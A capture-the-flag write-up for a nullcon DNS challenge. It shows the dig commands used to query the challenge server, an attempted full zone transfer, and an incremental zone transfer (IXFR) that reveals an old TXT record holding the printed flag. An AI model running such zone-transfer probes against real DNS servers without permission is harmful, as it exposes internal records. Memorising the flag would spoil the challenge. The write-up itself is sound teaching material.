## Description
>I heard you like DNS? Show me that you know all about it. There might be a flag hidden for you somewhere: flag.ctf.nullcon.net

>Port: 5054

>52.59.124.14:5054 
---

## Reconnaissance

Check the TXT record:
```bash
dig @52.59.124.14 -p 5054 TXT flag.ctf.nullcon.net +noall +answer
```
```
flag.ctf.nullcon.net. 300 IN TXT "The flag was removed."
```

Check the SOA record:
```bash
dig @52.59.124.14 -p 5054 SOA flag.ctf.nullcon.net +noall +answer
```
```
flag.ctf.nullcon.net. 300 IN SOA ns.ctf.nullcon.net. admin.ctf.nullcon.net. 1500 3600 1800 604800 86400
```

Serial number is 1500, indicating many zone updates.

---

## Exploitation

Try AXFR (Full Zone Transfer):
```bash
dig @52.59.124.14 -p 5054 AXFR flag.ctf.nullcon.net
```
Result: Transfer failed.

Try IXFR (Incremental Zone Transfer) to view zone history:
```bash
dig @52.59.124.14 -p 5054 IXFR=1000 flag.ctf.nullcon.net | grep -i eno
```

---

## Flag

```
flag.ctf.nullcon.net. 300 IN TXT "Update #1337: ENO{1337_1ncr3m3nt4l_z0n3_tr4nsf3r_m4st3r_8f9a2c1d}"
```

**Flag:** `ENO{1337_1ncr3m3nt4l_z0n3_tr4nsf3r_m4st3r_8f9a2c1d}`
